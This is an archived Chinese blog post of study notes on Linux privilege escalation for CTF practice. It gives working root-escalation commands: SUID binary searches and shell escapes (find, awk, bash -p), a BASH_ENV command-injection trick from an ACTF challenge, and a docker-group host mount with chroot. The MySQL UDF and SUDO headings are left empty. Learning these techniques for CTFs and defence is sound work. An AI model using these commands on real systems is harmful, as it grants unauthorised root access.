---
title: 我要学提权.jpg
author: Somokel
blog_name: 温婳霂
blog_url: https://somokel.github.io/
source_url: https://somokel.github.io/2025/04/26/%E6%88%91%E8%A6%81%E5%AD%A6%E6%8F%90%E6%9D%83-jpg
published_at: '2025-04-26'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- MISC
summary: 原谅我一点都不会提权。
license: 版权归原作者所有
content_hash: sha256:e3bddef49514d6cf73e026511ac088b2ec9c02976458844446686627e954dd6d
---

> **原文标题**：我要学提权.jpg
> **作者 / 博客**：Somokel（[温婳霂](https://somokel.github.io/)）
> **原文链接**：<https://somokel.github.io/2025/04/26/%E6%88%91%E8%A6%81%E5%AD%A6%E6%8F%90%E6%9D%83-jpg>
> **发布日期**：2025-04-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## SUID提权

### 什么是SUID

SUID(set uid)是linux中的一种特殊权限，可以让调用者以**文件拥有者**的身份运行该文件，而非调用者身份。于是运行root用户所拥有的suid的文件，执行该文件时就可以获得root用户的身份了。

Linux系统中引入了3个文件来管理用户组：

1.**`/etc/passwd`**：

- 存储用户的基本信息。
- 每个用户对应一行信息，共有7个字段用冒号隔开。
- 用户名：口令：用户标识号（UID）：组标识号（GID）：注释性内容：主目录：登录Shell
- 现在许多Linux系统（如SVR4）都使用了shadow技术，把真正的加密后的用户口令字存放到/etc/shadow文件中，而在/etc/passwd文件的口令字段中只存放一个特殊的字符，例如“x”或者“*”
- 登录Shell是用户登录时的默认Shell。例如`/bin/bash`（可登录），或`/sbin/nologin`（不允许登录）。

![image-20250507195928394](./images/01.webp)

2.**`/etc/shadow`**:

- 专门存储用户的密码信息（加密后的密码）。
- 只有root用户或具有足够权限的用户可以访问这个文件。

3.**`/etc/group`**:

- 存储系统中所有组的信息，例如组名、组ID（GID）以及组内的成员。

### 查找已有SUID权限的文件

```bash
find / -user root -perm -4000 -print 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \;
```

```bash
find / -perm -u=s -type f 2>/dev/null
/表示从文件系统的顶部（根）开始并找到每个目录
-perm 表示搜索随后的权限
-u = s表示查找root用户拥有的文件
-type表示我们正在寻找的文件类型
f 表示常规文件，而不是目录或特殊文件
2表示该进程的第二个文件描述符，即stderr（标准错误）

表示重定向
/dev/null是一个特殊的文件系统对象，它将丢弃写入其中的所有内容。
```

### 进行SUID提权

#### find命令提权

```
#先前利用以上查找suid文件查询到了/usr/bin/find 有suid权限

find 任意文件 -exec whoami \; -quit
#root
find 任意文件 -exec /bin/sh -p \; -quit
#whoami
#root
touch 1.txt #创建1.txt
/usr/bin/find 1.txt -exec whoami \;
```

#### 其他命令提权

| suid文件 | 提权命令 |
| --- | --- |
| /usr/bin/bash | bash -p |
| /usr/bin/csh | csh -b |
| /usr/bin/sh | sh -p |
| /usr/bin/ksh | ksh -p |
| /usr/bin/zsh | zsh |
| /usr/bin/find | find /etc/passwd -exec /bin/bash -p ; |
| /usr/bin/awk | awk ‘BEGIN {system(“/bin/bash”)}’ |
| /usr/bin/man | !/bin/bash |
| /usr/bin/more | !/bin/bash |

## $BASH_ENV变量提权

在Linux中，.bashrc用来初始化交互shell，而BASH_ENV用来初始化非交互shell。只要是在BASH_ENV变量中写入的语句，在每个shell脚本执行前，都会执行一次。于是我们可以通过该变量实现提权。

> **交互shell**
>
> shell与用户存在交互，用户登录后，在终端上输入命令，shell立即执行用户提交的命令。当用户退出后，shell也终止了。
>
> **非交互shell**
>
> 即shell与用户不存在交互，而是以shell script的方式执行的。shell读取存放在文件中的命令，并且执行。当它读到文件的结尾EOF时，shell也就终止了。

步骤如下：

1.得到一个Linux管理员使用su命令的账户

2.定义BASH_ENV变量

3.执行脚本

### 例子(2025ACTF《Hard guess》)

利用此处进行提权。

![fc9378785ada8cbaed6c53325efd1f27](./images/02.webp)

```bash
$ BASH_ENV='$(cat /root/flag 1>&2)'
#运行程序
$ /opt/hello
```

## 利用docker提权

```
$ id
uid=1000(user) gid=1000(user) groups=1000(user),1001(docker)
```

```
$ docker run -v /:/mnt -it alpine                                                                           / # chroot /mnt bash
root@324fe01ac433:/# ls
bin  boot  dev  etc  home  initrd.img  initrd.img.old  lib  lib32  lib64  libx32  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var  vmlinuz  vmlinuz.old

root@324fe01ac433:/# cd root
root@324fe01ac433:~# ls
flag

root@324fe01ac433:~# cat flag
flag{ATMB_root}
```

## MySQL提权

### UDF提权

## SUDO提权
